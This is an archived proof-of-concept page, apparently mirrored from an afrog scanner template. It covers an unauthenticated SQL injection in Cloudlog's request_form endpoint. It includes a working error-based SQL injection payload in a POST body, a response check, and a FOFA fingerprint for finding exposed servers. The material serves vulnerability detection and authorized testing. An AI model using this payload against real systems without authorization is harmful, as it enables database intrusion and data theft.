---
title: 'cloudlog-request-form-sqli: Cloudlog Request_form SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: magicbug
product: Cloudlog
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cloudlog-request-form-sqli.yaml
biupoc_url: https://poc.biu.life/ti/kMIu__KqkfOUIuM_Iu8WpcQtB7bKdzz2PuOGyHb6LfAhRxF4Me6FTkMQldtLTT-peoEvNvtMNy_hi9QOiQ0Hff8A0CtxvS4gK2o4
references:
- https://pentest-tools.com/vulnerabilities-exploits/cloudlog-sql-injection_29290
- https://chiggerlor.substack.com/p/unauthenticated-sql-injection-in-9a3
- https://nvd.nist.gov/vuln/detail/CVE-2024-48259
- https://s4e.io/tools/cloudlog-sql-injection-7333
- https://cert.kenet.or.ke/cve-2024-48259-cloudlog-cloudlog-sql-injection-vulnerability
- https://github.com/magicbug/Cloudlog
- https://www.linkedin.com/posts/cybrmonk_cloudlog-2615-allows-oqrsphp-requestform-activity-7251608093682278403-AEdv
---

# cloudlog-request-form-sqli: Cloudlog Request_form SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/kMIu__KqkfOUIuM_Iu8WpcQtB7bKdzz2PuOGyHb6LfAhRxF4Me6FTkMQldtLTT-peoEvNvtMNy_hi9QOiQ0Hff8A0CtxvS4gK2o4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Cloudlog
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cloudlog system has an unauthenticated SQL injection vulnerability in the request_form interface.Attackers can exploit this vulnerability to extract information from the database.fofa: icon_hash="-460032467"

## PoC

```yaml
id: cloudlog-request-form-sqli
info:
  name: Cloudlog Request_form SQL Injection
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Cloudlog system has an unauthenticated SQL injection vulnerability in the request_form interface.
    Attackers can exploit this vulnerability to extract information from the database.
    fofa: icon_hash="-460032467"
  reference:
    - https://github.com/wy876/POC/blob/main/Cloudlog/Cloudlog%E7%B3%BB%E7%BB%9Frequest_form%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: cloudlog,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /index.php/oqrs/request_form
      body: station_id=1 AND (SELECT 2469 FROM(SELECT COUNT(*),CONCAT(0x7162716b71,(SELECT (ELT(2469=2469,1))),0x7162716b71,FLOOR(RAND(0)*2))x FROM INFORMATION_SCHEMA.PLUGINS GROUP BY x)a)
    expression: response.status == 500 && response.body.bcontains(b'qbqkq1qbqkq1')
expression: r0()
```

独立文件：[`pocs/2025/2025_cloudlog-request-form-sqli-cloudlog-request-form-sql-injection.yaml`](../../pocs/2025/2025_cloudlog-request-form-sqli-cloudlog-request-form-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/cloudlog-request-form-sqli.yaml
- https://pentest-tools.com/vulnerabilities-exploits/cloudlog-sql-injection_29290
- https://chiggerlor.substack.com/p/unauthenticated-sql-injection-in-9a3
- https://nvd.nist.gov/vuln/detail/CVE-2024-48259
- https://s4e.io/tools/cloudlog-sql-injection-7333
- https://cert.kenet.or.ke/cve-2024-48259-cloudlog-cloudlog-sql-injection-vulnerability
- https://github.com/magicbug/Cloudlog
- https://www.linkedin.com/posts/cybrmonk_cloudlog-2615-allows-oqrsphp-requestform-activity-7251608093682278403-AEdv
